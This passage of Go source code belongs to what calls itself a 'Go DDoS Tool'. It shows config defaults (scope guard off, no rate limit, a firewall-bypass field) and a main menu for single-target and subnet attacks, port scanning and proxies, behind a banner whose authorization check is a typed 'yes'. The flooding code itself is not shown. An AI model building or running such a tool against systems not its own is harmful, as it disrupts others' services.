		case 13:
			config = Config{
				AttackTimeout:      60,
				MultiThreadEnabled: false,
				ThreadCount:        10,
				PacketSize:         1024,
				AutoRefresh:        true,
				SaveLogs:           true,
				BypassFirewall:     false,
				MaxSubnetThreads:   20,
				ScanTimeout:        1000,
				ScopeGuardEnabled:  false,
				AllowPrivateOnly:   false,
				RateLimitRPS:       0,
				RampUpSeconds:      0,
				HTTPProfile:        ProfileNormal,
				AgentOrder:         "random",
				HTTPMethod:         "GET",
				CacheBust:          false,
			}
			saveConfig(activeConfigPath)
			success("Default config restored")

		case 14:
			return
		}
	}
}

// ============ MAIN ============

func main() {
	if parseAndRunCLI() {
		return
	}

	// Set window title
	fmt.Print("\033]0;Go DDoS Tool - Ethical Testing\007")

	// Header
	printColor(colorGreen, "====================================================\n")
	printColor(colorGreen, "     Go DDoS Tool | Developed by: Khalequzzaman\n")
	printColor(colorGreen, "====================================================\n")
	printColor(colorYellow, "\n     ⚠️  ETHICAL USE ONLY  ⚠️\n")
	printColor(colorYellow, "     This tool is for:\n")
	printColor(colorYellow, "     - Internal Security Testing\n")
	printColor(colorYellow, "     - Authorized Penetration Testing\n")
	printColor(colorYellow, "     - Educational Purposes Only\n")
	printColor(colorYellow, "     - Network Performance Testing (Own Infrastructure)\n")
	printColor(colorYellow, "====================================================\n")
	printColor(colorRed, "\n     🛑 UNAUTHORIZED USE IS ILLEGAL 🛑\n")
	printColor(colorRed, "     Use only on systems you OWN or have\n")
	printColor(colorRed, "     WRITTEN PERMISSION to test.\n")
	printColor(colorRed, "     The developer is NOT responsible for misuse.\n")
	printColor(colorGreen, "====================================================\n\n")

	// Ask for confirmation
	confirmation := readLine("Do you have proper authorization to test? (yes/no): ")

	if strings.ToLower(confirmation) != "yes" && strings.ToLower(confirmation) != "y" {
		printColor(colorRed, "\n[!] Authorization required. Exiting...\n")
		printColor(colorRed, "    This tool is for ethical testing only.\n")
		os.Exit(0)
	}

	printColor(colorGreen, "\n[✓] Authorization confirmed. Proceeding...\n\n")

	// Load config
	loadConfig("config.json")

	// Main loop
	for {
		printColor(colorYellow, "\n📋 Main Menu:\n")
		printColor(colorYellow, "1. 🚀 Start Attack (Single Target)\n")
		printColor(colorYellow, "2. 🌐 Subnet Attack\n")
		printColor(colorYellow, "3. 🔍 Port Scanner & Banner Grabber\n")
		printColor(colorYellow, "4. 🩺 Extended Network Diagnostics\n")
		printColor(colorYellow, "5. 🔧 Configure Proxy\n")
		printColor(colorYellow, "6. 📊 View Statistics\n")
		printColor(colorYellow, "7. 💾 Save / Export Results (TXT/JSON/CSV/MD)\n")
		printColor(colorYellow, "8. 🛠️ Advanced Features\n")
		printColor(colorYellow, "9. 🧹 Validate Proxies\n")
		printColor(colorYellow, "10. ⚙️ Config & Scope Guard Settings\n")
		printColor(colorYellow, "11. 📋 Show Authorization Guidelines\n")
		printColor(colorYellow, "12. 🚪 Exit\n")

		choice := validateInt("Your choice (1-12): ", 1, 12)

		switch choice {
		case 1:
			startAttack()
		case 2:
			SubnetAttackMenu()
		case 3:
			portScannerMenu()
		case 4:
			extendedDiagnosticsMenu()
		case 5:
			configureProxy()
		case 6:
			showStats()
		case 7:
			exportResultsMenu()
		case 8:
			advancedFeatures()
		case 9:
			validateAllProxies()
		case 10:
			configureSettings()
		case 11:
			showEthicalGuidelines()
		case 12:
			printColor(colorGreen, "Exiting program...\n")
			return
		}
	}
}
